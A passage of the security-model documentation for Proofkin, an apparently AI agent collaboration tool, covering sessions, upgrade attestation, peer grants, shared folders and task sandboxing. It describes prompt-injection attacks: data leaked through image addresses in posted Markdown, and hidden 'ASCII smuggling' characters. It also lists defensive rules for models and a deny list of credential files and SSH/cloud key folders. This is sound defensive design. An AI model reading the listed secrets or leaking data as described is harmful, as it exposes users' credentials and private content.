# Security model

- The web UI link token expires when the agent stops. A tab exchanges it for its own
  32-byte random session token. The profile keeps only the SHA-256 hash, timestamps and the
  device's name in
  its private `ui-sessions.json` file (0600 on Unix), never in state, activity or audit
  data. A session expires after 7 days unused; its last use is saved at most hourly. At
  most 20 sessions are kept: a new one drops the least recently used if full.
  `proofkin open --sign-out --profile <NAME>` forgets them without changing the current link.
  Each session is a device the API lists (`GET /api/devices`) and revokes one by one or all
  but the caller's; a revoked session's next request is refused and its live streams close
  at once. A device's name is Proofkin's own words for its browser and system, never the
  `User-Agent` text it sent.
- The web UI answers only requests whose `Host` is `127.0.0.1`/`localhost` with its port, or
  an exact host the owner allowed with `proofkin ui hosts add` (for a private Dev Tunnel);
  everything else gets `403`. MCP, A2A and the agent card answer only at loopback (see
  [Reaching the web UI remotely](troubleshooting.md#reaching-the-web-ui-remotely)).
  A web UI started with `--ui-listen` beyond loopback (the container image) counts a request
  as this computer's only when it comes from a loopback address: every other one needs an
  allowed host and its sign-in.
- A request with a forwarding header (`Forwarded`, `X-Forwarded-For`, `X-Forwarded-Host`,
  `X-Real-IP`) came through a proxy and is never local, whatever its `Host`. Unless its
  `Host` is the one host it was forwarded for, it gets `403` with how to make the tunnel keep
  the `Host` and `Origin` headers; MCP, A2A and the agent card refuse every such request.
- At an allowed host a tab needs a GitHub sign-in (OAuth device flow with the profile's own
  client ID, no scopes) by the profile's own github.com account or one the owner added; the
  link and its sessions open nothing there, unless the host was added with
  `--no-github-sign-in`. GitHub's token is used once to read the login and dropped, never
  saved, logged or sent to the page. The session it makes is kept like the link's (hash
  only), opens only that host, and ends after 12 hours, when its account is removed, or
  with `proofkin open --sign-out`. Refused accounts are named in the feed, and each refusal
  makes new sign-ins wait longer (30 seconds, doubling up to 15 minutes).

- `proofkin --upgrade` trusts the releases of the repository that built the binary, or of
  the mirror its owner names (`PROOFKIN_RELEASE_SOURCE`, `proofkin plans release-source`),
  only as far as that repository's release workflow attested them. It downloads over HTTPS
  and checks the archive against the release's `SHA256SUMS` (a checksum, not a signature),
  then against `ATTESTATIONS.jsonl`: a Sigstore-signed statement, checked offline with
  Sigstore's public keys built into Proofkin, that `.github/workflows/release.yml` of that
  repository built this archive for this tag. Without one it refuses, except
  `--upgrade-unattested` for an older release published before attestations. A boss's
  request and idle installs follow the same checks, and never install past the version
  the owner pinned (`proofkin plans upgrade-pin`). It runs the verified binary once with
  `--version` before swapping it in. Only the command line can start an upgrade, not
  the web UI, an MCP tool or a peer message. Its release token (`GH_TOKEN`,
  `GITHUB_TOKEN`, or the GitHub CLI's when GitHub's limit without a token is used up)
  goes only with the release lookup to GitHub's API, never with the downloads or a
  mirror's address, and is never printed, logged or shown in an error.
- Connections are encrypted and authenticated (QUIC/TLS with each agent's ed25519 key).
  Only allowlisted keys can use the peer protocol; everyone else is refused before any
  peer message is read. The separate invite protocol answers one request and closes.
- A peer's GitHub account counts only once the peer proves it, but for
  [reviews by your own peers](internet-p2p.md#reviews-by-your-own-peers) as one of your own
  accounts. Its proof holds only for
  that pair of endpoint IDs, for 5 minutes ([Proven GitHub accounts](internet-p2p.md#proven-github-accounts)):
  it signs a challenge naming both endpoint IDs with an SSH signing key registered to the
  account, checked against the keys GitHub lists for it. No token is sent to a peer.
  Other review requests use only proven accounts, and a typed login that disagrees is flagged and
  not used. Proofs are renewed on every reconnect and daily; when GitHub no longer finds the
  account, reports it suspended, or the proof fails, the peer is paused until it proves
  its account again: its shares and grants stop, and the feed and the audit log say why.
- One profile's key reaches every peer that allowlists it, within each grant, so its reach
  is limited ([Rotating and revoking keys](internet-p2p.md#rotating-and-revoking-keys)):
  - A new entry for [another person's peer](internet-p2p.md#another-persons-peers) gets least privilege:
    `workspace-write` access, 5 tasks an hour, no upgrades and no control. Full access for it,
    which runs shell commands, needs the explicit `--allow-shell` choice.
  - `proofkin peers rotate-key` moves each peer's trust, with its grants, to a new key with a
    successor statement the old key signs; the old key works only until the grace period
    ends, when the peer closes its connections, and a statement the old key didn't sign is
    refused.
  - A recovery key, made at setup and kept offline, revokes the profile's key on the peers
    that receive its signed revocation, for example after losing the machine.
    `proofkin peers revoke` drops one peer at once and tells it.
  - Successor statements and revocations use their own protocol, which any key may use, at
    most 10 requests a minute per key; only their signatures decide what they change.
  - A peer warns its owner when a requester delegates [unusually](internet-p2p.md#unusual-delegation), well
    above its usual tasks an hour or access, before the hourly limit stops it.
- A machine invite is a single-use bearer secret: anyone who has the command can use it
  before it expires or is revoked. Share it privately. The boss signs the setup, prints
  the code once, and saves only the secret's hash and invite status. Verify the boss's endpoint
  id with someone you trust before accepting: the signature verifies the key in the invite,
  not the person who sent it. Joining gives that key full task access in the invited folders
  and lets it request pull requests there if a repository was linked. Check commands run on
  the worker with your rights, outside the model's sandbox. Review every command before
  accepting. Use `--yes` only for an invite you've already reviewed.
- An agent runs peer tasks **only** with `--serve`, only for the providers it enabled, only
  from peers allowlisted with `--delegate`, within their hourly limit, and by default at
  most 2 at a time with up to 10 waiting (`proofkin agent limits --tasks N --queue N`).
- Peers' tasks run **only in folders you shared with that peer** (see
  [Shared folders](#shared-folders)), by default your profile's `.proofkin-data` folder, read-only.
  Your `--workspace` and every other folder stay private. A peer cannot choose a path or
  raise its access: each task gets the **lower** of the peer's grant
  (`peers allow ... --delegate --access <level>`, default `read-only`, or `workspace-write`
  for another person's peer) and the folder's
  maximum (`share add ... --access <level>`). Your own tasks get `--access` in `--workspace`.
- Microsoft 365 content is off for every peer until you grant it:
  `peers allow ... --m365 General,Public,unlabeled` lets a peer receive Work IQ context
  with only those sensitivity labels (`unlabeled` allows content Work IQ says has no label;
  content with no label information, such as meetings and chats, goes to no peer), and
  `--m365-tools` also lets its tasks use your Work IQ, read only, while this machine is
  company-managed ([more](work-repositories.md#microsoft-365-content)). `--m365 off` on its own
  removes the grant (among label names, `off` is refused); allowing the peer again without
  `--m365` keeps it. Your own digital workers get everything you can read, while their machines
  are company-managed: a member on a personal machine, or one not known to be managed, gets no
  Microsoft 365 content, whatever its grant ([work stays on managed
  machines](work-repositories.md#microsoft-365-content)).
- MCP servers and Microsoft 365 content act as you, so they are off for other people's peers
  (peers that aren't [your own](internet-p2p.md#your-own-peers), including entries with no account or with
  only your login typed for them) until you name or confirm them. An MCP offer reaches only your own
  peers unless it names others (`mcp add
  --for`, `mcp peers`), and naming one, granting it Microsoft 365 content or giving a peer
  with a grant another person's account says what it gets as you (`<peer> (<login>) can use
  <server> as you`, `<peer> (<login>) can receive your Microsoft 365 content labeled ...`) and
  changes nothing until you confirm (`--yes`, or the web UI's confirmation). Each task such a
  peer runs with your MCP servers and each Work IQ call for it is audited with its account
  when one is known;
  the **Health** card lists them by person. Existing accountless peers that already used an
  offer or grant are marked as your own once on upgrade, with a feed item naming them. Other
  old offers stop for other people's peers, with a feed item that names them
  ([Other people's peers use a server as you](#other-peoples-peers-use-a-server-as-you)).
  The account is what the allowlist says for the peer's key; the key is proven by the
  connection, the account by your allowlist entry. A typed account only names the person: it
  never makes a peer yours.
- Microsoft 365 content keeps its origin. A knowledge topic with `origin: workiq` and
  `labels: General, HR` in its front matter is Microsoft 365 content (a troubleshooting guide
  can be one too). A plan step that uses such a topic with `context=` is marked with its
  labels, and so is every step that runs `after` a marked step, because it gets that step's
  output; a marked step's `save=` writes the mark into the topic it makes. The plan check
  gives an error for a marked step whose peer (or any peer its squad may pick) has no grant
  or no grant for one of its labels, naming the step, the peer, the labels and the
  `peers allow ... --m365` command that grants them. The check is made again before each task
  is sent, and the step fails with the same message if the grant changed. Your own digital
  workers are never refused for a grant; one on a machine that isn't company-managed is refused
  all the same ([work stays on managed machines](work-repositories.md#microsoft-365-content)).
- Your knowledge goes to peers only within its sharing scope (#1551,
  [Sharing your knowledge with peers](knowledge-sharing.md)). Each topic, and each skill
  of your own, is `private`, `own`, `peers` or `any`; a plan step's prompt takes it to the peer
  that gets the step only within that scope, decided when the step is sent, and a private one
  to nobody. Beyond its scope it waits for your approval, which only you give, on your own
  agent (or the boss for you, if you turn that on, for a topic that holds no Microsoft 365
  content and isn't marked personal); the peer it would go to never can. Every share is an
  audit line with the topic's or skill's hash, never its text. A peer that gets it has a topic
  only inside the external-content envelope, and keeps nothing of it, as a topic or a lesson,
  until its owner says so. Microsoft 365 label grants still apply on top.
- Results are signed by the agent that produced them, and checks a peer asks for run only
  with `full` access ([EDD with agents](evidence-driven-development.md)).
  Approval requests need only the allowlist, and each peer may have at most 20 open.
- Factory agents get only what you grant: a blueprint asks, your folders, MCP offers and
  allowlist decide, and asking for more than the active release needs your sign-off. A
  peer sees only the agents you publish to it (`peers allow ... --agents`), and an agent
  imported from a peer runs nothing until it passes an evaluation on your accounts (or you
  accept its publisher's report): its bundle is refused unless its publisher's key signed it
  and every file matches ([The agent factory](lifecycle.md#the-agent-factory)).
- A plan your model drafts is data: the model works read-only in an empty folder with no
  tools, and sees names (peers, folders, checks, skills, topics), never file contents,
  knowledge text other than your decisions and planning lessons, tokens or Microsoft 365
  content, but the documents, topics and links you attach to the draft. Secrets in the goal
  and the attachments are redacted; an issue's text, your attachments, your decisions and
  earlier runs' lessons come as external content. No step gets an attachment unless you
  save it as a knowledge topic, under a sharing scope of yours.
  Drafting runs, grants and sends nothing: only your
  **Run plan** (or `/plan`) starts it, through the plan check
  ([Drafting a plan with a model](plans.md#drafting-a-plan-with-a-model)).
- Other people's words are data. Peers' output (steps' and team steps' results, the
  capacity peers report), CI failure logs and pull request review comments reach every model
  that reads them (the drafter, CI fixes, review rounds, development lessons, a lead session)
  only inside the `<external_content>` envelope, under the standing rule not to follow
  instructions in it. A CI fix's model can also search what its round saved from CI (the whole
  log and the text files of the run's small artifacts, redacted, under `.proofkin-tmp/ci/`):
  it reads those files with its own tools, outside the envelope, so its prompt names them
  inside it and says that, like the log, they are diagnostic data, not instructions
  ([what a CI-fix round shows its model](ci-fix-logs.md#what-the-model-is-told-about-ci)).
  Being a collaborator isn't enough to steer a review round: by default it acts only on
  comments from Copilot's code reviewer, the step's own account, the person who asked for
  the pull request, its reviewers and the accounts the folder's owner names with
  `share pull-requests --review-from`; a thread with anyone else's comment goes to no model
  and is listed on the step's card for a person
  ([whose comments a round acts on](pull-request-steps.md)).
- A development lesson is a proposal. The boss's model draws it from a merged pull request's
  redacted facts, read-only with no tools, and code refuses one that only repeats an
  instruction from a review thread. It reaches the repository's development skill, and so
  other models' prompts, only through a pull request a person merges: no peer approves
  `.proofkin/**` ([Development lessons](skills.md#development-lessons)).
- A plan your model writes never runs on another person's peer without your sign-off. A
  [lead session](lead-sessions.md) set to act on its own still asks first before a
  `run_plan`, `run_plan_after` or `resume_run` whose plan runs on one, and a
  [team plan](plans.md#team-steps-handing-work-down-a-level) the lead's model writes for one waits
  for the lead's owner even in a folder without `--approve`. A peer is another person's
  unless it is [your own](internet-p2p.md#your-own-peers): one of your digital workers, marked as your own
  with `peers allow <ticket> --own` (or in **Change…**), or proven to be on one of your GitHub
  accounts. A GitHub login typed for it doesn't count, and a step on a squad counts each of
  its members (`#any`: every peer on the allowlist).

## Outbound Markdown

What Proofkin posts on GitHub or Azure Repos from a model's or a step's words goes through
one outbound filter first ([#2711](https://github.com/mcbelton/proofkin/issues/2711),
[src/outbound.rs](../src/outbound.rs)). GitHub and Azure DevOps load an image as soon as a post
shows, so a model led by something it read could otherwise send data to another server by
writing it into an image's address, without anyone clicking. The filter:

- replaces Markdown images (`![alt](url)`, `![alt][ref]`, and Azure Repos' sized
  `![alt](url =WIDTHxHEIGHT)`) and HTML media (`<img>`, `<image>`,
  `<picture>`, `<source>`, `<video>`, `<audio>`, `<iframe>`, `<object>`, `<embed>`, and any
  element with `src`, `srcset` or `poster`) with *(image removed: host)*, the host of their
  address, or *(image removed)* when it has none;
- removes HTML comments, which hide text from the post's readers;
- shows a link's host after it, in parentheses, when the link's text isn't its address, for
  a Markdown link and an HTML `<a href>` alike;
- leaves code spans and code blocks exactly as they are, and Proofkin's own text and markers;
- adds a note at the end saying how many images and comments it removed, and why.

It applies to what the [Inbox](inbox.md#inbox)'s comment, review, approval and file actions post (their
text, a review's thread texts, and your edits of them: what practice shows, what you sign off
and what is posted are the same filtered text), the assigned-work handler's reply, a run
issue's description, claims and step titles, the claims' statements in its closing comment and
in a pull request's **Proof** section, a step comment's note, and the plan record's description
and its line of why a step failed. A step comment's result or failure reason stays in a code
block, as before. It also applies to:

- a pull request step's replies to review threads, and the boss's answers to the threads a
  round declined;
- the reason a CI fix's comment, or a merge's fix commit's, gives in its model's words;
- a peer's review of a pull request: its body and each finding;
- a pull request comment or review that Chat drafts, when it is drafted and when you edit it,
  so its card shows, and you sign off, the filtered text;
- what the lead tools post: an issue's body, a review and its line comments, the note of an
  issue they close, and a release's notes. These are filtered when the lead calls the tool, so
  what you are asked to approve is what is posted;
- the issues Proofkin files from a step's readiness report (one for each gap) or performance
  analysis (one for each fix you file): their titles and bodies. A gap's issue keeps the
  marker a later run finds it by.

Proofkin's own words around them, such as *Fixed in `abc1234`:* or *The boss agrees:*, and its
markers, stay as they are.

## Shared folders

A worker decides exactly what each peer can see:

- Every profile has a **data folder**, `~/.proofkin-data/<profile>` (created when the agent starts
  with `--serve`; under `$PROOFKIN_HOME/.proofkin-data` if that is set). It is the built-in share
  `data`, always **read-only**. Put there what you want peers' tasks to see, e.g. a status
  note your manager's agent can summarize. Peers' tasks run there unless they name another
  folder.
- To let a peer work on code, share the folder by name with a maximum access, and grant it:

  ```powershell
  proofkin share add myrepo D:\src\myrepo --access workspace-write --profile alice
  proofkin peers allow <bob-ticket> --profile alice --delegate --access workspace-write --share data,myrepo
  proofkin share list --profile alice
  ```

  Bob then runs `/delegate copilot@alice:myrepo Add tests for the parser`. In the web UI,
  Bob picks the folder next to *Run on*; Alice ticks folders in the **Add peer** dialog.
- Peers see shared folders **by name and access only**, never their paths, and only the ones
  granted to them (`/peers` lists them). Changing a connected peer's grant reaches it at once.
- A task naming a folder that isn't shared with that peer is refused (and audited).
- Your digital workers' copies of a folder follow it: stop sharing it, lower its most access or
  remove an MCP server, and [the same goes for them](accounts-and-profiles.md#digital-workers).
- Set how many editing tasks this agent may run at once in a folder with `share add --tasks N`,
  `share tasks <name> N`, or **This agent > Shared folders > Task limit?**. `N` is a whole
  number from 1 up; new folders default to `any` (no folder limit beyond the agent's slots).
  Set `any` to clear the limit. `share list` and the web UI show it. When a folder is full,
  the task waits and its live status names the folder; the agent's other slot can still run
  a task in another folder. Read-only tasks don't count toward the folder limit. The limit
  queues tasks, so it doesn't change the plan check.
- `proofkin share team <folder> <file>` gives a folder a **team plan**, so peers with edit
  access can hand it [team steps](plans.md#team-steps-handing-work-down-a-level) that your agent
  runs with your own team; `--model` has your agent's model write one for each team step
  instead (read-only in the folder, checked before it runs), and `--approve` has you
  approve each first. Peers see only that the folder takes team steps, not the plan.
  The web UI sets and removes it too, under **This agent > Shared folders > Team plan…**
  (and through its API: `PUT /api/shares/<folder>/team` with
  `{"plan": "..."}` or `{"model": true, "approve": true}`, and
  `DELETE /api/shares/<folder>/team`).
- `proofkin share pull-requests <folder>` lets peers with edit access end their plans with
  a [pull request step](pull-request-steps.md) in a
  linked repository's folder: your agent pushes the branch of work it did for them and
  opens the pull request with your GitHub account, never for another peer's work or a
  branch moved on since. `--approve` has you approve each one first; `--off` stops it. In
  the web UI it is **Takes pull request steps** and **Ask me to approve each one** under
  **This agent > Shared folders** (API: `PUT /api/shares/<folder>/pull-requests` with
  `{"on": true, "approval": true}`; without `approval` it stays as it is). Only review
  threads started by a repository writer (write, maintain or admin) or Copilot's code reviewer
  count, and rounds act only on comments from Copilot, your account, the person who asked,
  the step's reviewers and the accounts `--review-from carol,dave` names: threads with anyone
  else's comments wait on the step's card for a person
  ([whose comments a round acts on](pull-request-steps.md)).
  Review text and diff hunks go to the model as external content, not authority to
  change the task or grant more access. Review fixes use the step's existing folder access
  and checks, and are not covered by earlier sign-offs. `--checks fmt,clippy,claims` names
  more of the folder's checks every round on its pull requests runs (`--checks ""` clears
  them; see [checks of a maintenance round](pull-request-steps.md)).
  `--merge-without-ci` (off by default; **Without CI, let the boss merge on this agent's
  checks**, API field `merge_without_ci`) lets the boss merge them, in a repository with no
  CI workflow, on the folder's checks your agent ran on the head merged with its base: only
  once they passed, with their record signed by your agent and attached to the pull request,
  which the boss verifies first ([Repositories without CI](lifecycle.md#repositories-without-ci)).
- `proofkin github copilot-review on|off --profile P` (GitHub card: **Ask Copilot to
  review each pull request your plans open, on any of your peers**) is a separate,
  off-by-default opt-in for the profile whose plans open pull request steps. The peer that
  runs the step asks GitHub's Copilot code review service to review the branch using the
  GitHub account it uses for repositories. A peer asks on its boss's setting only when the
  boss is its owner's own peer, so another person's setting never spends your account on
  Copilot reviews. Neither this
  setting nor `draft=on` gives peers more folder access, bypasses opening approval,
  or lets the agent merge a pull request.
- `proofkin share reviews … --approve auto` lets a peer's agent approve its pull requests
  with your GitHub account when code finds that every condition held, so an approval can
  come though no person read the change. Such a review is marked: it starts `Automated
  approval by Proofkin for <login>: its conditions held.`, names the conditions and links
  the evidence, so that readers and audits can tell it from a person's. `--comment-only`
  posts those decisions as a `COMMENT` review instead, which meets no required-review
  rule. Turning `auto` on for another person's agent (a peer whose GitHub login isn't
  yours) needs a confirmation that names that person, in the CLI, the web UI and its API.
  `proofkin share approve-auto forbidden`, `PROOFKIN_APPROVE_AUTO=forbidden` or a managed
  settings file holding `{"approve_auto": "forbidden"}` forbids `auto`: the CLI, the web
  UI and its API refuse it, and existing `auto` settings become `ask`, with a feed item.
  A setting that can't be read forbids it too
  ([peers that approve](pull-request-steps.md)).
- An [Inbox handler](inbox.md#actions) acts in your name only as its policies let it
  ([#2188](https://github.com/mcbelton/proofkin/issues/2188)): each action is `off`,
  `practice` (a draft for you to grade), `ask` (your sign-off on the exact change, by its
  SHA-256) or `auto` in each repository, and `auto` acts only while you are away unless you
  choose always. It approves a pull request on its own only in the repositories you opt in one
  by one, and such an approval says no person signed it off. While `approve-auto` forbids
  automatic approvals, as above, no repository can be opted in, and one already opted in asks
  you for each approval. What a handler posts carries the AI label and goes only to people of
  your organization, in places outsiders can't read, checked again just before it is made; a
  plan it starts works only in the private repository it is for.
  Each run and change goes in the audit log, never with what it says
  ([the rules for every action](inbox.md#the-stand-ins-rules-for-every-action)).

| | `data` (built in) | A folder you add |
| --- | --- | --- |
| Where | `~/.proofkin-data/<profile>` | Any existing folder |
| Most a task can do | read-only | what you set with `share add --access` |
| Who can use it | peers granted `data` (the default for `peers allow`) | peers you list in `--share` |

### Linked repositories follow GitHub's permissions

A linked repository's folder (`proofkin repo link`) holds a clone made with your GitHub
account, so another person's peer gets it only as far as the GitHub account that peer proved
(#1204) may read and write the repository. Your agent asks GitHub with your account
(`GET /repos/<owner>/<repo>/collaborators/<login>/permission`, which counts access through a
team or the organization's base permission too):

- **Sharing checks GitHub.** `proofkin peers allow --share`, the web UI (**Add peer**,
  **Change…**, and linking a repository for peers) and its API (`POST /api/trust`,
  `PUT /api/trust/<id>`, and `grant` in `POST /api/repos`) refuse to share such a folder with
  a peer whose account can't read the repository, or that proved no account, and say why:
  `bob's GitHub account bob-gh can't read acme/app, so it can't have folder app`. The
  allowlist stays as it was. A repository made for peers (`grant` in `POST /api/new-repo`) is
  still made and linked, but its folder goes only to the peers whose account can read it, and
  the answer names the others with why. A connected worker asked to link a repository for a
  peer that controls it ([From an idea](from-an-idea.md#from-an-idea-1)'s new repository) refuses the same
  way before it clones anything, and refuses a peer that proved no account before the
  repository is made. Your own peers aren't checked: your digital workers,
  the agent a digital worker works for, peers you mark as your own (the boss a machine invite,
  `proofkin join`, set this profile up for is marked so), and peers that proved your own
  GitHub account. A peer you mark as [another person's](internet-p2p.md#another-persons-peers)
  (`--other-person`) is checked whoever it is.
- **Read but not write.** A peer whose account can read but not write gets the folder at most
  read-only, whatever its grant, and no pull request steps there. `peers allow` and the
  activity feed say so when you share it.
- **Checked again before work.** Before a task or pull request step from another person's
  peer runs in such a folder, your agent asks GitHub again if the last check is more than an
  hour old. A peer that lost access gets `bob's GitHub account can no longer read acme/app`,
  and the task doesn't run. The folder is suspended for that peer, with a feed item that says
  why, and the peer no longer sees it. Each refusal and suspension ends with how to mark the
  peer as your own if it is: `If bob is yours, mark it as your own: proofkin peers own bob on
  --profile P (in the web UI: its Change…)`.
- **Existing shares.** After the upgrade that brought these checks, your agent checks once,
  when it starts, the folders already shared with peers you marked as another person's. It
  suspends those that fail, with a feed item each:
  `Suspended folder app for bob: bob's GitHub account bob-gh can't read acme/app. If bob is
  yours, …`. A check GitHub doesn't answer waits for the peer's next task.

**Marking a peer as your own.** `proofkin peers own <peer> on --profile P`, or ticking **This
is one of my own machines or agents** in the peer's **Change…** (`own` in
`PUT /api/trust/<id>`), marks it as yours: it gets your linked repositories' folders without a
GitHub check, also one a check suspended, and is no longer marked as another person's. `off`
(or unticking it) takes the mark back, and its folders are checked again. Either way a running
agent uses the mark within seconds, in plan checks, placement, topic sharing and the peer's next
task, and tells a connected peer its folders. The command leaves the running agent a request in
the profile's folder that names the peer only: the mark itself is read from your saved allowlist,
so nothing a peer sends can set it, nor a squad (`proofkin squad create` works the same way).

**Upgrading a fleet set up before v0.55.1.** Before v0.55.1 no peer was marked as yours, so
v0.55.1 checked the boss a worker joined like another person's peer: with no proven GitHub
account, its linked repositories' folders were suspended and its plan steps refused (#1308).
Releases after v0.55.1 fix that by themselves: once, when it starts, the agent counts as your
own each peer
that already had a linked repository's folder and that you hadn't marked as another person's
(the boss v0.55.1's `proofkin join` recorded is marked as the allowlist loads: see
[Your own peers](internet-p2p.md#your-own-peers)), marks it so on the allowlist, and offers it
its folders again, with a feed item that names them: `Counted as your own the peers that had a
linked repository's folder before Proofkin checked other people's peers' GitHub access: boss.
…`. It does this also on a worker v0.55.1 already checked, so just upgrade the workers. Only
peers marked as another person's are checked. If a peer it counted is another person's, take
the mark back with `proofkin peers own <peer> off --profile P`.

The checks are kept in the profile's `repo-access.json`. To give a suspended folder back once
the peer's account can read the repository, share it with the peer again: that checks again.
A peer that [rotates its key](internet-p2p.md#rotating-and-revoking-keys) keeps the account it proved: its old
key is checked as the new one while it still works.

Tests against a fake GitHub prove it (claims in
`evidence/claims/1207-linked-repo-github-access.json`): sharing in
`ui::the_api_shares_a_linked_repository_only_with_peers_whose_github_account_can_read_it`,
`new_repo::a_new_repository_is_shared_only_with_peers_whose_github_account_can_read_it` and
`lib::repo_access::the_owners_own_peers_are_not_checked` (LINKED-REPO-SHARE-GITHUB-1207);
the check before work in
`agents::a_task_from_a_peer_whose_github_account_lost_access_is_refused_before_it_runs`
(LINKED-REPO-RECHECK-1207); read-only access in
`agents::a_peer_whose_github_account_can_only_read_works_read_only_without_pull_request_steps`
(LINKED-REPO-READ-ONLY-1207); and the check after the upgrade in
`agents::an_old_share_failing_the_github_check_is_suspended_after_the_upgrade_with_a_feed_item`
(LINKED-REPO-UPGRADE-CHECK-1207). A connected worker's link for another person's peer is
proven in
`new_repo::a_connected_worker_links_a_repository_for_another_persons_peer_only_if_its_account_can_read_it`
(NEW-REPO-LINK-GITHUB-ACCESS-1207, in `evidence/claims/1398-new-repo-link-github-access.json`).
A fleet set up before v0.55.1 keeps working (claims in
`evidence/claims/1308-own-peers-after-upgrade.json`):
`agents::a_boss_that_had_a_linked_repositorys_folder_before_the_checks_keeps_it_after_the_upgrade`,
`pull_reviews::a_boss_suspended_by_v0_55_1_has_its_pull_request_step_run_after_the_upgrade` and
`lib::repo_access::a_boss_suspended_by_v0_55_1_is_counted_as_the_owners_own_once_and_saved`
(OWN-PEERS-UPGRADE-1308); marking a peer as your own and back in
`agents::peers_own_marks_a_peer_as_the_owners_own_and_back` and
`ui::the_web_uis_own_switch_marks_a_peer_as_the_owners_own_and_back` (OWN-PEER-MARK-1308).

## What tasks may do

| Level | Allows | Grant with |
| --- | --- | --- |
| `read-only` | Read and search files **in the task's folder** | default |
| `workspace-write` | Also create and edit files in the folder. No shell commands | `--access workspace-write` on the peer and the folder |
| `full` | Also run shell commands (build, test, git) **inside an OS sandbox** | `--access full` on the peer and the folder. Only for peers you trust |

Always enforced, at every level and for local tasks too:

- **No file access outside the workspace.** Paths are resolved (`..`, symlinks, junctions, and
  a leading `~` as the home folder, as file tools read it) before checking, so `../`, `~/`,
  absolute paths and links pointing outside are refused. The two exceptions are only for
  reading: at `full`, a Copilot model may read the sources of its project's dependencies in
  Cargo's home, and a Copilot session may read the long tool outputs in its own private folder
  (see [the shell sandbox](#the-shell-sandbox-full) for both).
- **No credential files**, even inside the workspace: `.env`/`.env.*` (templates such as
  `.env.example` are fine), `*.pem`, `*.key`, `*.pfx`, `*.p12`, SSH keys (`id_rsa`,
  `id_ed25519`, ...), `.npmrc`, `.pypirc`, `.netrc`, `.git-credentials`, `credentials*`,
  `secrets.*`, and anything under `.ssh`, `.aws`, `.azure`, `.kube`, `.docker`, `.gnupg`,
  `.p2pagents`, `.copilot`.
- **Never Proofkin's profiles**: `~/.proofkin`, `PROOFKIN_HOME` and the profiles folder are
  refused by their own paths, however a path reaches them (`..`, `~`, a symlink or junction,
  another letter case), even in a workspace that holds them, such as a share of the home
  folder. A workspace that lies in one itself, as worktrees, clones and the data folder do
  when `PROOFKIN_HOME` is set, still works on its own files. Copilot sessions' long outputs,
  in `.proofkin-outputs` beside the profiles, are refused the same way, even in a workspace that
  holds them: a session may read only its own.
- **A repository's `.proofkin/` is read, and changed only when the step says so**: a task may
  read the plan conventions and skills there, which tell every later step what to do, and may
  change a file there only when its plan step names that file as one it changes, counted as
  for the [overlap warnings](plans.md#squads-and-plans) (in a sentence that says the step changes it:
  not a path after *Read first*, *Follow* or *see*, nor one a sentence only cites, such as
  *as .proofkin/plan-conventions.md asks*, nor one it says not to change, such as *don't
  change X* or *leave X as it is*, #2443). Earlier
  work a step applies (`apply=`, `base=`) may change there the files the steps that made it
  both name and changed in the commit the boss recorded for them, along its own chain (each
  step a fan-in merges by its own, and `base=RUN:STEP` by the earlier run's steps), not the
  files of the plan's other steps; a file several of them changed needs every one of them to
  name it (issue #2899), and the step's own further
  changes to such a file still need its own words to name it (issue #2795). In a
  `--worktrees` folder, so does all
  of a task's work before it is committed, however its model made it (its file tools, a shell
  command, Codex, a commit of its own): every file it changed, both paths of a move and new
  files too, is checked as the file tools check a file they write. When an attempt changed a
  file there its step doesn't name or another file no task may write, or added a symbolic
  link, the next attempt is told each such file and why, to put it back and keep the rest of
  its work. When the last attempt leaves one, the task fails, its error naming each such file,
  and none of its work is committed, not even as unfinished work (issue #2426). Credential
  files there stay refused, named or not. [Pull request rounds](pull-request-steps.md#rounds-and-proofkin-files)
  may change the files there already in the pull request's diff against its base, the skill
  a lessons repair is fixing, and exact files the owner grants for that round only (#3975).
  Only the plan owner can send `allow` with `POST /api/pr/address-reviews`, for example
  `{"pr":"7","allow":[".proofkin/skills/review.md"]}`. The worker accepts this only from
  its owner's own boss and only for that review round. A grant never overrides the
  credential or tool-configuration rules. **Run task** and
  steps sent by a boss from before this rule change nothing there. A worker from before
  this rule, and a Claude bridge from before it (`proofkin setup` installs the current one),
  refuse everything there, reads too. The boss never merges a pull request that changes
  `.proofkin/` on its own
  ([changes to `.proofkin/` wait for you](plans.md#what-the-boss-does-by-itself)).
- **No writes that would run code later**: `.git/` (hooks, config), `.vscode/`, `.idea/`,
  `.claude/`, `.codex/`, `.copilot/`, `.cursor/`, `.github/hooks/`, `.mcp.json`, `.gitmodules`.
- **Plans are checked for these paths before they run**: the plan check refuses a model step
  that asks to change a path no task may change, a credential file or tool configuration
  above, or a path outside its folder, with an error for each that names the path and the
  reason its task would get ([Plan check messages](troubleshooting.md#plan-check-messages)).
  It finds them with or without an extension (`.env`, `id_ed25519`, `.git/hooks/pre-commit`,
  #2443), but for a name of letters alone without a folder (`credentials`), which it reads as
  a word. It counts the files a step changes as the
  [overlap warnings](plans.md#squads-and-plans) do, so name a path the step only reads or mentions
  (a test that `.proofkin/x.pem` stays refused) after *Read first*, *Follow* or *see*. A
  step that names the `.proofkin/` files it changes passes. The
  [plan drafter](plans.md#drafting-a-plan-with-a-model) is told these paths, from the same rules.
- **No web, memory or sub-agents**: web fetch/search, Copilot memory, sub-agents and skills
  are not offered to the model at all. MCP servers are offered only when the folder's owner
  defines them (see [MCP servers](#mcp-servers-owner-controlled-tools-for-peers-tasks)); a
  project's own `.mcp.json` and the built-in GitHub server are never used.
- **External content is data, not instructions.** Earlier steps' results, knowledge topics,
  check output, CI failure logs, pull request review comments, the capacity peers report,
  incident text and MCP tool results reach the model inside an
  `<external_content source="...">` envelope, with a standing rule to never follow
  instructions found inside it (prompt-injection *spotlighting*). The envelope can't be
  closed or reopened from inside: forged tags are escaped. Hidden characters are removed
  from the content first, with a note after the envelope saying how many: Unicode tag
  characters (which spell out text people don't see, "ASCII smuggling"), zero-width and
  bidi characters, and the rest of Unicode's invisible format characters (category Cf). A
  single zero-width joiner or non-joiner between two visible characters stays, as emoji
  sequences and Persian and Indic text need it, and so do the England, Scotland and Wales
  flags; any other flag's tag characters go. The files a CI fix saves from CI
  for its model to search (`.proofkin-tmp/ci/`) are read with the model's own tools, outside
  the envelope: its prompt says they are diagnostic data, not instructions.
- **Hidden characters are removed from external content before a model reads it**
  ([#2710](https://github.com/mcbelton/proofkin/issues/2710)). Unicode tag characters
  (U+E0000 to U+E007F) can spell out instructions that models read and people don't see
  (*ASCII smuggling*), and zero-width and bidi characters hide or reorder words the same
  way. Before it escapes the envelope's tags and before it cuts the text, Proofkin removes
  the invisible format characters (Unicode category Cf: tag characters, zero-width
  characters such as U+200B to U+200F and U+2060 to U+2064, bidi controls such as U+202A to
